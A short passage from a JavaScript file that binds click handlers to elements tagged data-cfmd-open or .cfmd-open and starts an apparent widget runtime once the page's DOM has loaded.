        var list = document.querySelectorAll('[data-cfmd-open],.cfmd-open');
        for (var i = 0; i < list.length; i++) {
            list[i].addEventListener('click', cfmdClickHit, true);
        }
    }
    if (window.__CFMD_CLICK) {
        if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', cfmdBindClick);
        } else {
            cfmdBindClick();
        }
        if (window.__cfmdWant) cfmdOpen();
    } else if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', cfmdRuntimeBoot);
    } else {
        cfmdRuntimeBoot();
    }
})();
